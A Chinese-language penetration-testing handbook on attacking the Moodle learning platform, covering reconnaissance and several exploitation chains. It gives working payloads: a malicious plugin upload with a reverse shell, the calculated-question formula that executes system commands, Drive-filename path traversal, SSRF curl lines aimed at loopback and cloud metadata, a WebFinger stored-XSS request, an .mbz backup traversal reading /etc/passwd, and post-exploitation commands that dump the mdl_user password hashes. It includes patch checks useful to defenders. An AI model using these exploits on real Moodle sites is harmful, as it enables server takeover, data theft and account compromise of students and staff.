---
attack_surface: [认证/授权绕过, 注入类, 配置缺陷]
impact: [远程代码执行, 信息泄露, 身份伪造]
risk_level: 严重
prerequisites:
  - Moodle 站点目录结构与插件类型（mod/blocks/theme/auth/local）
  - Moodle 角色与 capability 模型（moodle/site:config、repository/googledocs:view）
  - PHP 与 HTTP 基础
related_techniques:
  - file-upload
  - ssrf
  - xss-cross-site-scripting
  - path-traversal
  - deserialization
  - credential-dumping
difficulty: 高级
tools:
  - droopescan
  - moodlescan
  - badmoodle
  - CMSmap
  - curl
  - jq
  - Metasploit
---

# Moodle — LMS 平台攻击面与 RCE 利用手册

> 关联文档：[File Upload](../../Files/File%20Upload/README.md) · [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md) · [Cloud SSRF](../../User%20input/Reflected%20Values/SSRF/Cloud%20SSRF.md) · [XSS](../../User%20input/Reflected%20Values/XSS/README.md) · [PHP Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Moodle 是使用 PHP 开发的开源学习管理系统（LMS），攻击面集中在插件安装、计算题公式求值、仓库文件选择、备份恢复和日志渲染：具备相应 capability 的账号可以上传恶意插件或用计算题公式执行代码，未打补丁的版本还存在 Google Drive 文件名任意写、WebFinger 重定向存储型 XSS、`.mbz` 备份路径穿越等问题。典型攻击链有两条：教师或管理员会话 → 插件上传或计算题公式注入 → RCE；备份恢复 → `contenthash` 路径穿越读取服务器文件 → `config.php` 数据库凭据 → 导出 `mdl_user` 凭据。本文涉及的名词：capability（Moodle 的权限点，如 `moodle/site:config`）、sesskey（Moodle 的会话 CSRF token）、`.mbz`（Moodle 课程备份包）、`contenthash`（备份 `files.xml` 中文件内容的哈希字段）、WebFinger（MoodleNet 用于解析远端 profile 的协议）。

## 1.1 攻击面

| 攻击面 | 入口/原语 | 认证要求 | 直接后果 |
|---|---|---|---|
| 插件安装 | Site administration → Plugins → Install plugins；`moodle/site:config` | Manager 或管理员级 capability，且插件安装未禁用 | 上传恶意插件，RCE |
| 计算题公式 | `/question/bank/editquestion/question.php` 的答案公式 | 可创建/编辑计算题（通常为教师） | 公式求值执行 PHP，RCE |
| Google Drive 仓库文件名 | 文件选择器中选择 access-controlled link | 认证用户；`repository/googledocs:view`；仓库与系统 OAuth 已配置 | 服务端任意文件写，可能升级为 RCE |
| URL 抓取 | `calendar/import.php`、文件选择器 URL 下载器 | 认证用户（公开描述未细化到具体权限） | 认证 SSRF、内网探测、云元数据访问 |
| WebFinger 重定向 | `tool_moodlenet_verify_webfinger` | 能调用该 AJAX 的会话（guest 视配置而定） | 管理员查看 live log 时触发存储型 XSS |
| 备份恢复 | `/backup/restorefile.php` 的 `.mbz` 备份 | 可恢复课程备份的用户 | 任意文件读（文件被复制进文件池） |
| 配置文件与数据库 | `config.php`、`mdl_user` | 已取得命令执行或本地文件访问 | 凭据泄露、账号接管 |
| 版本元数据 | `README.txt`、`lib/upgrade.txt`、`composer.lock`、behat feature | 未认证（文件可读时） | 精确指纹、缩小漏洞面 |

## 1.2 分类依据

按利用原语与权限边界划分。插件上传和计算题公式属于“已认证用户把合法功能变成代码执行”；Google Drive 文件名是“合法文件选择变成服务端任意文件写”，只有目标路径可写且可执行 PHP 时才升级为代码执行。三者前置条件差异很大：插件安装要求站点级配置权限，Google Drive 任意写依赖特定仓库配置，计算题公式只要求题目编辑权限，因此分节处理。SSRF、WebFinger XSS 和 `.mbz` 路径穿越则分别对应“URL 抓取时校验与解析不一致”“拒绝路径仍进入日志渲染”“备份元数据被当作可信路径输入”三类服务端输入处理问题。后利用部分单独成节，因为它发生在已取得文件读或命令执行之后，不再依赖新的外部入口。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 自动扫描

自动扫描器主要用于指纹识别；版本候选必须人工确认，再与 Moodle 官方安全公告和 Snyk 这类包漏洞追踪交叉核对（[官方安全公告](https://moodle.org/security/)、[Snyk](https://security.snyk.io/package/composer/moodle%2Fmoodle)）。

#### droopescan

`droopescan` 从暴露文件与路径指纹 Moodle 版本和插件（[droopescan](https://github.com/SamJoan/droopescan)）；输出中的 `Possible version(s)` 只是候选，不能直接当作已确认版本。

```bash
pip3 install droopescan
droopescan scan moodle -u http://moodle.example.com/<moodle_path>/

[+] Plugins found:
    forum http://moodle.schooled.htb/moodle/mod/forum/
        http://moodle.schooled.htb/moodle/mod/forum/upgrade.txt
        http://moodle.schooled.htb/moodle/mod/forum/version.php

[+] No themes found.

[+] Possible version(s):
    3.10.0-beta

[+] Possible interesting urls found:
Static readme file. - [http://moodle.schooled.htb/moodle/README.txt](http://moodle.schooled.htb/moodle/README.txt)
Admin panel - [http://moodle.schooled.htb/moodle/login/](http://moodle.schooled.htb/moodle/login/)

[+] Scan finished (0:00:05.643539 elapsed)
```

候选版本可用同一安装的 `version.php` 和 `lib/upgrade.txt` 人工复核；插件与主题枚举结果也要回到 `/mod/`、`/blocks/`、`/theme/` 下的实际文件确认，避免把 404 页面特征误判为已安装组件。

#### moodlescan

社区 `moodlescan` 使用版本产物和自带漏洞库（[moodlescan](https://github.com/inc0d3/moodlescan)）；扫描前先刷新数据库。示例通过 behat feature 文件把版本定位到 `Moodle v3.9.0-beta`，漏洞结果为 0 条——这只代表自带漏洞库未命中，不能证明目标安全。

```bash
# Install from https://github.com/inc0d3/moodlescan
python3 moodlescan.py -a                    # Refresh vuln/version DB first
python3 moodlescan.py -k -r -u http://moodle.example.com/<moodle_path>/

Version 0.8 - May/2021
.............................................................................................................

By Victor Herrera - supported by www.incode.cl

.............................................................................................................

Getting server information http://moodle.schooled.htb/moodle/ ...

server         	: Apache/2.4.46 (FreeBSD) PHP/7.4.15
x-powered-by   	: PHP/7.4.15
x-frame-options	: sameorigin
last-modified  	: Wed, 07 Apr 2021 21:33:41 GMT

Getting moodle version...

Version found via /admin/tool/lp/tests/behat/course_competencies.feature : Moodle v3.9.0-beta

Searching vulnerabilities...

Vulnerabilities found: 0

Scan completed.
```

漏洞库过期、刷新失败或被目标拦截时，结果同样可能显示 0 条；需要结合 `-a` 的输出与数据库更新时间判断。behat feature 文件能给出精确版本，是因为它随发行分支打包，内容与分支强相关。

#### badmoodle

```bash
git clone https://github.com/cyberaz0r/badmoodle
cd badmoodle && pip3 install -r requirements.txt
./badmoodle.py -u https://moodle.example.com/<moodle_path>/ -l 3 -s -o badmoodle.json
```

`badmoodle` 适合在单纯版本识别之外做更多检查：level 2/3 会做 404 页面指纹、哈希比较和插件/主题枚举，项目还带社区漏洞模块。使用前确认工具维护状态与依赖兼容性；404 指纹与哈希比较可能受主题、缓存和反向代理影响，结果需要人工复核。

#### CMSmap

```bash
pip3 install git+https://github.com/dionach/CMSmap.git
cmsmap http://moodle.example.com/<moodle_path>
```

CMSmap 是通用 CMS 扫描器，对 Moodle 的适配程度和输出判读要结合目标版本人工确认，不能把扫描器报出的漏洞直接当作可利用结论。

### 2.1.2 CVE 与版本核对

自动工具只能完成指纹，通常不足以证明可利用性。确认版本后，必须人工核对 Moodle 官方安全公告与包漏洞追踪：Moodle 安全公告见 [官方安全公告](https://moodle.org/security/)，Snyk 的 Moodle 包漏洞页见 [Snyk](https://security.snyk.io/package/composer/moodle%2Fmoodle)。具体 CVE 编号与受影响版本区间以这些来源为准，不要仅凭扫描器的版本候选下结论。

### 2.1.3 手工枚举

大量 Moodle 侦察仍来自本不应可读、却经常可读的文件：

```bash
curl -sk https://moodle.example.com/<moodle_path>/README.txt
curl -sk https://moodle.example.com/<moodle_path>/lib/upgrade.txt | head
curl -sk https://moodle.example.com/<moodle_path>/composer.lock | head
curl -sk https://moodle.example.com/<moodle_path>/admin/tool/lp/tests/behat/course_competencies.feature | head
curl -sk https://moodle.example.com/<moodle_path>/question/upgrade.txt | head
```

侦察时的重点目标：

- `README.txt`、`lib/upgrade.txt`、`question/upgrade.txt`、`composer.lock`、`composer.json` 和 `admin/environment.xml` 经常泄露足够多的元数据，可指纹到精确分支。
- `tests/behat/*.feature` 文件可能暴露功能、插件，有时还能给出非常精确的版本指纹（`moodlescan` 正是利用这一点）。
- 确认分支后，只枚举 `/mod/`、`/blocks/`、`/theme/`、`/auth/`、`/local/` 下真实存在的插件和主题，不要盲目喷洒通用的 Moodle CVE。

判读时把 403 和 404 分开记录：403 表示路径存在但访问被拒绝，404 表示路径不存在；只有 200 才按文件泄露处理。

## 2.2 前置条件与限制

| 技术 | 认证/权限 | 版本或配置前提 | 关键限制 |
|---|---|---|---|
| 插件上传 | `moodle/site:config` | 插件安装未禁用；Web 服务器可写代码目录 | Manager 角色名不等于该 capability；ZIP 结构必须匹配插件类型 |
| Google Drive 任意写 | 认证用户；`repository/googledocs:view` | 影响版本：低于 4.5.11、5.0.0–5.0.6、5.1.0–5.1.3；修复于 4.5.11 / 5.0.7 / 5.1.4。Google Drive 仓库启用、系统 OAuth 已配置、可用 access-controlled link | 需要接受链接的表单；目标路径可写；补丁在 `prepare_file()` 中应用 `clean_param(..., PARAM_FILE)` |
| 计算题公式注入 | 可创建/编辑计算题 | 4.4.0–4.4.1、4.3.0–4.3.5、4.2.0–4.2.8、4.1.0–4.1.11 及更早版本；修复于 4.4.2 / 4.3.6 / 4.2.9 / 4.1.12。 | 题目必须保存成功；通配符替换可能破坏 payload |
| DNS rebinding SSRF | 认证用户 | 存在 URL 抓取入口与 IP 允许列表；攻击者控制 DNS | 主要对 HTTP/HTTPS 80/443 有效；IMDSv1 才可直接读元数据 |
| IPv4-mapped IPv6 绕过 | 认证用户 | 低于修复版本 5.2.2 / 5.1.6 / 5.0.9 / 4.5.13 | 需要可控的 URL 抓取输入；IPv6 字面量要加方括号 |
| WebFinger XSS | 能调用该 AJAX 的会话 | 受影响：4.5.0–4.5.1、4.4.0–4.4.5、4.3.0–4.3.9、4.1.0–4.1.15（4.2 状态未确认）；修复于 4.5.2 / 4.4.6 / 4.3.10 / 4.1.16。攻击者控制的 HTTPS WebFinger 端点；存在漏洞的 live-log 渲染器 | 需要管理员打开 `/report/loglive/index.php`；直接放在 `profileurl` 的 HTML 会被处理 |
| `.mbz` 任意文件读 | 可恢复课程备份 | 低于修复版本 5.2.1 / 5.1.5 / 5.0.8 / 4.5.12 | 需要一个包含可下载 File 资源的合法备份；目标文件要对 Web 用户可读 |
| 后利用 | 已有命令执行或文件读 | 能读取 `config.php` 或连接数据库 | `mdl_` 前缀、库名和 mysql 路径都因安装而异 |

表中版本号的含义按行区分：明确写「影响版本」或「受影响」的行给出该漏洞的受影响区间与修复版本；写「低于修复版本」的行表示对应分支低于其各自的修复版本时受影响（同一行的多个版本号分属不同分支，不能跨分支按大小比较）。未达到相应分支修复版本的部署按受影响处理，精确的受影响区间以官方安全公告为准。自动扫描器的版本候选、插件枚举结果和漏洞命中都需要人工复核。

---

# 0x03 插件上传 RCE

## 3.1 通过 Site administration 安装恶意插件

### 3.1.1 机制

账号具备 `moodle/site:config` capability 且插件安装开启时，可以通过 Site administration 的插件安装器上传 ZIP。标准 Manager 角色不一定拥有该 capability，应以实际能力测试结果为准，而不是只看显示的角色名。插件安装本质上是把代码写入 Web 目录并由 Moodle 注册，因此一旦成功，恶意插件就是正常功能的一部分。插件安装的官方说明见 [MoodleDocs — Installing plugins](https://docs.moodle.org/en/Installing_plugins)。

### 3.1.2 怎么用（payload 原样）

1. 以具备 `moodle/site:config` 的账号登录，进入 **Site administration → Plugins → Install plugins**。
2. 上传恶意插件 ZIP。示例附件为 `moodle-rce-plugin.zip`，位于源仓库 `src/files/moodle-rce-plugin.zip`；包内是经典的 pentestmonkey PHP 反弹 shell，使用前解压、修改 IP/端口，再重新压缩。该附件不复制进本笔记库。
3. 安装完成后，按插件内路径触发 payload：

```bash
http://domain.com/<moodle_path>/blocks/rce/lang/en/block_rce.php?cmd=id
```

4. 也可以使用 Moodle_RCE 项目获得由 `cmd` 参数控制的普通 PHP shell，参考 [Moodle_RCE](https://github.com/HoangKien1020/Moodle_RCE)。

### 3.1.3 条件与失败场景

- 必须同时满足两个条件：账号拥有 `moodle/site:config`，且站点的插件安装功能开启；只有 Manager 角色名不代表满足前者。
- Web 服务器必须对代码目录有写权限；只读部署无法完成安装。
- ZIP 的结构必须符合 Moodle 的插件类型与组件名；示例路径对应 `blocks/rce`，组件名或目录不一致时触发路径也会变化。
- 旧分支上，曾有从教师账号经选课提权到 Manager、再开启插件安装的路径；该描述没有给出具体版本，测试时应逐跳验证选课提权与能力变更是否成立。
- 安装成功但访问 URL 没有执行 PHP 时，检查 Web 服务器对该路径的处理器配置与文件权限。
- 检测点在插件安装事件、新出现的插件目录和代码目录的哈希变化。

---

# 0x04 Google Drive 仓库文件名任意文件写

## 4.1 Drive 元数据文件名路径穿越

### 4.1.1 机制

在未打补丁的站点上（受影响：低于 4.5.11、5.0.0–5.0.6、5.1.0–5.1.3；修复于 4.5.11 / 5.0.7 / 5.1.4，MSA-26-0006 / MDL-88423），Google Drive 仓库启用、配置了系统 OAuth 账号，且可用 access-controlled link 时，能在 Moodle 文件选择器里选择 Drive 文件的用户可影响服务端下载路径。默认的认证用户角色拥有 `repository/googledocs:view`，但用户还需要一个接受 access-controlled link 的表单，例如作业提交（[MoodleDocs — Google Drive repository](https://docs.moodle.org/503/en/Google_Drive_repository)）。这与安装插件不同：它利用的是文件的 Drive 元数据名称，而不是 Moodle 文件选择器中输入的名称。

在 4.5.7 / 5.0.3 及之后的分支，调用链为：`repository_googledocs::reference_file_selected()` 获取原始 Drive 名称 → `download_file()` → `repository::prepare_file()` 将其拼接到 `make_request_directory()`，未剥离路径分隔符。补丁在 `prepare_file()` 中应用 `clean_param($filename, PARAM_FILE)`，把文件名限制为纯名称。更早版本（如 4.3）通过 Google Drive API 复制文件，但仍使用未校验的 `prepare_file()`。

### 4.1.2 怎么用（payload 原样）

1. 在关联的 Google Drive 账号放置一个带无害标记的二进制文件，然后把它的 Drive `name` 改成包含足够 `../` 的穿越字符串，从 Moodle 的请求临时目录到达一个已知可写的测试路径；路径和穿越深度因安装而异。使用对该文件有权限的 OAuth token 调 Drive API 修改元数据（[Google Drive API — files.update](https://developers.google.com/workspace/drive/api/reference/rest/v3/files/update)），不改变文件内容。

```bash
# DRIVE_FILE_ID identifies the existing binary file; TRAVERSAL_NAME is its new name.
jq -n --arg name "$TRAVERSAL_NAME" '{name: $name}' |
  curl -sS -X PATCH "https://www.googleapis.com/drive/v3/files/$DRIVE_FILE_ID" \
    -H "Authorization: Bearer $GOOGLE_ACCESS_TOKEN" \
    -H 'Content-Type: application/json' --data-binary @-
```

2. 在 Moodle 中把该 Drive 文件选为 **access-controlled link** 并保存表单。若目标是可写路径，抓取到的**文件内容**会被写到请求目录之外；一个可写且可执行 PHP 的 Web 路径可以把这变成 RCE。先用无害标记证明写入，不要假定 webroot 可写。从任意写到执行的条件另见 [File Upload](../../Files/File%20Upload/README.md)。
3. 补丁检查：确认 `prepare_file()` 中是否存在 `clean_param($filename, PARAM_FILE)` 归一化；存在则是直接的代码级检查点。

### 4.1.3 条件与失败场景

- 上述前提缺一不可：Google Drive 仓库启用、系统 OAuth 已配置、access-controlled link 可用、用户拥有 `repository/googledocs:view` 且有接受该链接的表单。
- 目标路径必须可写，穿越深度必须从请求临时目录算到该路径；不同安装的目录结构不同，需要先探测或由报错推断。
- OAuth token 必须有权修改该文件元数据；只读 token 无法改 `name`。
- 补丁存在时，`PARAM_FILE` 会剥离路径分隔符，穿越不成立。
- 仓库被禁用、没有系统 OAuth 或表单不接受 access-controlled link 时，入口不存在。
- 只清理文件选择器里输入的名称并不能修复该问题，因为漏洞使用的是 Drive 元数据中的原始名称。
- 影响版本：低于 4.5.11、5.0.0–5.0.6、5.1.0–5.1.3；修复于 4.5.11 / 5.0.7 / 5.1.4（MSA-26-0006，MDL-88423；HeroDevs 页面把该问题标为 CVE-2026-7275，但该 CVE 在 MITRE 仍为 RESERVED，尚无公开记录）；官方公告见 [官方安全公告](https://moodle.org/security/)，补丁提交见 [Moodle 补丁 — Filename should be a name only](https://github.com/moodle/moodle/commit/fd20dcb0cdf6c91a6b8b0fc35c44d7c2ec78ea66)，路径穿越分析见 [HeroDevs 分析](https://www.herodevs.com/vulnerability-directory/cve-2026-7275)。

---

# 0x05 计算题公式注入 RCE

## 5.1 Calculated questions 答案公式求值

### 5.1.1 机制

2024 年披露的计算题 RCE 影响 **4.4.2 / 4.3.6 / 4.2.9 / 4.1.12** 修复之前的分支：能**创建或编辑计算题**的用户可以把答案公式变成代码执行。（CVE-2024-43425；受影响：4.4.0–4.4.1、4.3.0–4.3.5、4.2.0–4.2.8、4.1.0–4.1.11 及更早版本。）计算题的答案公式由服务端求值，攻击者构造的 PHP 表达式随求值过程执行。所需权限是题目编辑能力，通常教师或培训师角色即可满足，但应以实际 capability 为准。

### 5.1.2 怎么用（payload 原样）

1. 打开 quiz editor（`/mod/quiz/edit.php?cmid=<cmid>`），收集 `sesskey`、`courseContextId` 和题目 `category`。
2. 通过 `/question/bank/editquestion/question.php` 创建一道 **calculated** 题目。
3. 设置恶意答案公式，例如：

```php
(1)->{system($_GET[chr(97)])}
```

4. 继续 wizard（`wizardnow=datasetdefinitions` → `wizardnow=datasetitems`），直到题目保存。
5. 重新打开题目 URL，追加 `&a=id`（或任意命令）执行。

如果 Moodle 试图把 `{system($_GET[chr(97)])}` 当作通配符变量，编辑生成的 `select` 元素，在提交前把选中值强制为 `0`，使占位符在求值时**不被替换**。Rapid7 还发布了 Metasploit 模块 `exploit/linux/http/moodle_rce`，可自动化该流程（[Rapid7 Metasploit 模块 — moodle_rce](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/moodle_rce.rb)）。

字符限制更严时，可用 `acos(2)`、XOR 生成字符串和 PHP 变量函数构造 payload；这些技巧的展开见 HackTricks 的 php-tricks-esp 页（本库暂无对应文档，待建）。

### 5.1.3 条件与失败场景

- 需要创建或编辑计算题的权限；默认教师角色通常具备，但部分站点会收紧角色能力。
- 目标是低于上述修复版本的分支；已修复版本会对公式求值做限制。
- 题目必须保存成功；wizard 中途退出或校验失败不会触发求值。
- 通配符替换会改写 payload，必须按上面的方法把生成的 `select` 选中值固定为 `0`。
- `chr(97)` 对应字符 `a`，所以命令参数名是 `a`；换成其他参数名时要同步修改 `chr()` 的值。
- 可用 Metasploit 模块自动化，也可按上述流程手工重放。
- 影响版本：4.4.0–4.4.1、4.3.0–4.3.5、4.2.0–4.2.8、4.1.0–4.1.11 及更早版本；修复于 4.4.2 / 4.3.6 / 4.2.9 / 4.1.12（CVE-2024-43425）。研究原文见 [RedTeam Pentesting](https://blog.redteam-pentesting.de/2024/moodle-rce/)，自动化模块见 [Rapid7 Metasploit 模块 — moodle_rce](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/moodle_rce.rb)。

---

# 0x06 SSRF

## 6.1 URL 抓取校验与 DNS 解析不一致（DNS rebinding）

### 6.1.1 机制

2025 年 Quarkslab 指出，Moodle 的 URL 抓取逻辑中，主机/IP 允许列表检查与最终 `curl_exec()` 请求不一定使用同一次 DNS 解析结果。这形成 TOC/TOU DNS rebinding，可绕过 IP 黑名单，构成认证 SSRF。

研究提到的攻击者可控入口有两类：

- **日历订阅**：`calendar/import.php`
- **文件选择器 URL 下载器**：Moodle 先抓取攻击者 HTML 页面，再下载页面中嵌入的图片 URL

### 6.1.2 怎么用

1. 准备攻击者控制的域名与 DNS，让同一域名在允许列表检查时解析到允许的地址，在最终 `curl_exec()` 时解析到内网地址。
2. 把 URL 提交到日历订阅或文件选择器 URL 下载器。
3. 若走文件选择器，返回一个带 `img` 标签的 HTML 页面，让 Moodle 代你发起后续抓取。
4. 目标是 `localhost` 或内网 Web 应用，优先尝试 HTTP/HTTPS 的 80/443 端口。
5. 若 Moodle 运行在启用 IMDSv1 的云环境，SSRF 可能足以读取实例元数据并进一步横向。

通用绕过手法与云环境利用见 [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md) 和 [Cloud SSRF](../../User%20input/Reflected%20Values/SSRF/Cloud%20SSRF.md)。

### 6.1.3 条件与失败场景

- 需要认证；公开描述没有把权限细化到具体 capability，测试前先确认目标入口的会话要求。
- 目标必须存在 IP 允许列表；没有校验时不需要 DNS rebinding。
- 攻击者需要控制 DNS，并能影响校验与请求两次解析的结果；解析器缓存、TTL 和连接复用都可能破坏时序。
- 主要对 HTTP/HTTPS 80/443 有价值；其他端口和协议取决于抓取实现。
- 只有 IMDSv1 才可直接读取实例元数据；IMDSv2 需要额外条件。
- 出口防火墙、允许列表二次校验或抓取器禁用都会导致失败。
- CVE 编号与影响版本以官方公告为准（[官方安全公告](https://moodle.org/security/)）；研究原文见 [Quarkslab](https://blog.quarkslab.com/auditing-moodles-core-hunting-for-logical-bugs.html)。

## 6.2 IPv4-mapped IPv6 黑名单绕过

### 6.2.1 机制

修复于 **5.2.2 / 5.1.6 / 5.0.9 / 4.5.13** 的 URL 下载器绕过滥用 IPv4-mapped IPv6 字面量。旧版本把 `::ffff:127.0.0.1` 这类地址只按 IPv6 规则比对，没有再套用等价的 IPv4 规则（例如 `127.0.0.0/8`）比对，于是以映射形式写出的被禁 IPv4 目标会被接受。

这是表示形式不匹配，不是 DNS rebinding：目标是 IPv6 字面量，最后 32 位编码一个 IPv4 地址。补丁会归一化映射地址，并用解包后的 IPv4 值匹配精确地址、范围和 CIDR 规则。

### 6.2.2 怎么用（payload 原样）

在任何可控的 URL 抓取输入上尝试映射字面量，尤其是文件选择器 URL 下载器：

```bash
# Loopback, RFC1918 and link-local/metadata examples. -g disables curl URL globbing.
curl -g 'http://[::ffff:127.0.0.1]/'
curl -g 'http://[::ffff:10.0.0.10]/'
curl -g 'http://[::ffff:169.254.169.254]/latest/meta-data/'
```

### 6.2.3 条件与失败场景

- 目标版本低于上述修复版本；补丁会归一化地址并重新匹配 IPv4 规则。
- 需要一个可控的 URL 抓取输入，并且允许列表本来会拦截对应的 IPv4 目标。
- URL 中的 IPv6 字面量必须放在方括号里；`curl -g` 用于关闭 URL globbing，避免方括号被当作通配符。
- 目标显式拒绝 IPv6，或抓取器只接受 IPv4 时，绕过不成立。
- 检测时关注发往 `::ffff:` 形式地址的出站请求，以及解析后落在 RFC1918、回环或 link-local 的目标。
- CVE 编号与影响版本以官方公告为准（[官方安全公告](https://moodle.org/security/)）；补丁提交见 [Moodle 补丁 — Treat IPv4-mapped IPv6 addresses as IPv4](https://github.com/moodle/moodle/commit/415dd3776c1e23a77aa07a287a7bd8a1ab44323a)。

---

# 0x07 存储型 XSS：被拒绝的 WebFinger 重定向

## 7.1 WebFinger 302 Location 进入 live log

### 7.1.1 机制

受影响版本（CVE-2025-26529：4.5.0–4.5.1、4.4.0–4.4.5、4.3.0–4.3.9、4.1.0–4.1.15；4.2 状态未确认）上，`tool_moodlenet_verify_webfinger` 接受类似 `probe@attacker.example` 的 MoodleNet profile，并请求 `https://attacker.example/.well-known/webfinger`。输入使用 `PARAM_NOTAGS`，因此把 HTML 直接放进 `profileurl` 不是有效路径；攻击者控制的 WebFinger 端点可以返回一个 HTTP 重定向，其 `Location` 路径中包含 HTML。Moodle 会阻止跳转到本地地址，但被拒绝的 URL 仍可能进入事件描述。旧 live-log 表格在管理员打开 `/report/loglive/index.php` 时把该描述按 HTML 渲染。这是通过日志查看器触发的[存储型 XSS](../../User%20input/Reflected%20Values/XSS/README.md)，不是 HTTP 重定向响应中的脚本执行。

### 7.1.2 怎么用（payload 原样）

若 guest 会话能调用该 MoodleNet AJAX 方法，用它自己的 `MoodleSession` cookie 和 `sesskey` 重放请求；把域名换成你控制的 HTTPS WebFinger 端点；`course` 和 `section` 是必需的整数参数。

```bash
curl -sS "$BASE/lib/ajax/service.php?sesskey=$SESSKEY&info=tool_moodlenet_verify_webfinger" \
  -H "Cookie: MoodleSession=$SESSION" -H 'Content-Type: application/json' \
  --data '[{"index":0,"methodname":"tool_moodlenet_verify_webfinger","args":{"profileurl":"probe@attacker.example","course":1,"section":1}}]'
```

无害验证时，让 WebFinger 端点返回下面的重定向，并由管理员查看 live log。本地 URL 不需要抓取成功：被拒绝且未转义的值就是 payload 载体。直接在 `profileurl` 中放 HTML 可能在被抓取前被剥离，第二跳的 `Location` 才是关键区别。

```http
HTTP/1.1 302 Found
Location: http://127.0.0.1/<img src=x onerror=alert(1)>
```

尝试前检查部署中的 `report/loglive/classes/table_log.php`：修复版用 `format_text(..., FORMAT_PLAIN)` 渲染 `get_description()`，而不是原样返回。仅凭被阻止的主机响应不能证明 XSS；攻击需要存在漏洞的 live-log 渲染器，且管理员查看注入的事件。

### 7.1.3 条件与失败场景

- 需要能调用 `tool_moodlenet_verify_webfinger` 的会话；guest 是否可调取决于站点配置。
- 攻击者需要一个 HTTPS WebFinger 端点，并返回 302、在 `Location` 路径中携带 HTML。
- `PARAM_NOTAGS` 会处理直接放在 `profileurl` 里的标签，因此必须走第二跳重定向。
- 被拒绝的 URL 必须实际进入事件描述；如果该路径不记录，就没有存储型载体。
- 存在漏洞的 live-log 渲染器是必要条件，且需要管理员打开 `/report/loglive/index.php` 查看事件。
- 修复版将描述按 `FORMAT_PLAIN` 渲染；检查 `table_log.php` 即可确认。
- 影响版本：4.5.0–4.5.1、4.4.0–4.4.5、4.3.0–4.3.9、4.1.0–4.1.15（4.2 状态未确认）；修复于 4.5.2 / 4.4.6 / 4.3.10 / 4.1.16（CVE-2025-26529）。研究原文见 [Alvaro Balada](https://nightbloodz.github.io/moodle-CVE-2025-26529/)，相关源码见 [Moodle 4.4.5 external.php](https://raw.githubusercontent.com/moodle/moodle/v4.4.5/admin/tool/moodlenet/classes/external.php)、[Moodle 4.4.5 profile_manager.php](https://raw.githubusercontent.com/moodle/moodle/v4.4.5/admin/tool/moodlenet/classes/profile_manager.php)，补丁见 [Moodle 补丁 — Format live-log descriptions as plain text](https://github.com/moodle/moodle/commit/b5e57653017da9d65a241909e05f5d3dfe17284d)。

---

# 0x08 任意文件读取：`.mbz` 备份 `contenthash` 路径穿越

## 8.1 `.mbz` 文件记录 `contenthash` 路径穿越

### 8.1.1 机制

在 **5.2.1 / 5.1.5 / 5.0.8 / 4.5.12** 修复之前的分支上，能恢复课程备份的用户可以把 `files.xml` 中的文件记录变成服务端文件读取原语。Moodle 同时用攻击者控制的 `contenthash` 计算解压备份 `files/` 目录下的路径，并把它当作最终路径组件，且事先不要求它是 40 位小写 SHA-1。因此以 `..` 开头的值可以逃出解压目录；选中的本地文件随后被复制进 Moodle 文件池，成为恢复出来的资源。这属于[路径穿越](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)在备份格式中的变体。

### 8.1.2 怎么用（payload 原样）

从一个包含可下载 **File** 资源的合法备份开始，这样文件记录与活动映射已经有效：

```bash
file course.mbz
mkdir mbz && bsdtar -xf course.mbz -C mbz
grep -rn '<contenthash>' mbz/files.xml

# Replace the contenthash of the chosen downloadable file record with, for example:
# <contenthash>../../../../../../../../../../../../etc/passwd</contenthash>

(cd mbz && zip -qr ../crafted.mbz .)
```

辅助命令已替换：原文使用 `rg -n '<contenthash>' mbz/files.xml`，此处改为等价的 `grep -rn`；备份改造与 payload 未改动。

通过 `/backup/restorefile.php` 上传 `crafted.mbz`，完成恢复，再下载恢复出来的 File 资源。穿越深度只需足够到达文件系统根。修复代码拒绝任何非空且不匹配 `^[a-f0-9]{40}$` 的 `contenthash`；把这个不变量作为安全的补丁检查，而不是真的去读敏感文件。

### 8.1.3 条件与失败场景

- 需要恢复课程备份的权限；公开描述没有给出 capability 名，按实际角色逐项测试。
- 必须有一个合法备份，且其中包含可下载的 File 资源和有效的活动映射。
- 备份内部结构要包含 `files.xml` 与 `files/` 目录；`contenthash` 是文件记录中的字段。
- 目标文件必须对 Web 用户可读；`/etc/passwd` 通常可读，`/etc/shadow` 通常不可读。
- 修复版本会校验 40 位 SHA-1，非空且不匹配的值被拒绝。
- 恢复失败时检查 `contenthash` 是否被重写、文件记录是否与备份内容匹配。
- 另一组与序列化 `source`/repository-reference 相关的 PHP 对象注入机制见 [PHP Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md)，与本节的备份路径穿越是不同问题。
- CVE 编号与影响版本以官方公告为准（[官方安全公告](https://moodle.org/security/)）；补丁提交见 [Moodle 补丁 — Validate file record data on restore](https://github.com/moodle/moodle/commit/027897e061591f9b3a985a489d053773f8514246)。

---

# 0x09 后利用

## 9.1 定位 `config.php` 数据库凭据

### 9.1.1 机制

Moodle 的数据库连接信息保存在 `config.php` 中，该文件通常位于站点根目录，也可能因部署方式位于其他路径。拿到命令执行或文件读取后，先定位并读取该文件。

### 9.1.2 怎么用

```bash
find / -name "config.php" 2>/dev/null | grep "moodle/config.php"
```

重点读取 `$CFG->dbtype`、`$CFG->dbhost`、`$CFG->dbname`、`$CFG->dbuser`、`$CFG->dbpass` 和 `$CFG->prefix`；`$CFG->dataroot` 指向 moodledata，也可能包含备份、缓存或其他敏感文件。

### 9.1.3 条件与失败场景

- `find` 需要足够的文件系统权限；低权限 Web 用户可能漏掉目标文件。
- 路径过滤 `moodle/config.php` 依赖目录名；自定义安装或改名部署会漏，必要时去掉 `grep` 或扩大搜索范围。
- 多实例环境可能找到多个 `config.php`，逐个确认 `$CFG->wwwroot` 与 `$CFG->dataroot` 对应哪个站点。
- `config.php` 可能被 Web 服务器或权限设置保护为不可读。

## 9.2 从数据库导出凭据

### 9.2.1 机制

用 `config.php` 中的凭据连接数据库，从 `mdl_user` 导出邮箱、用户名和口令哈希，为进一步账号接管或离线破解做准备。

### 9.2.2 怎么用

```bash
/usr/local/bin/mysql -u <username> --password=<password> -e "use moodle; select email,username,password from mdl_user; exit"
```

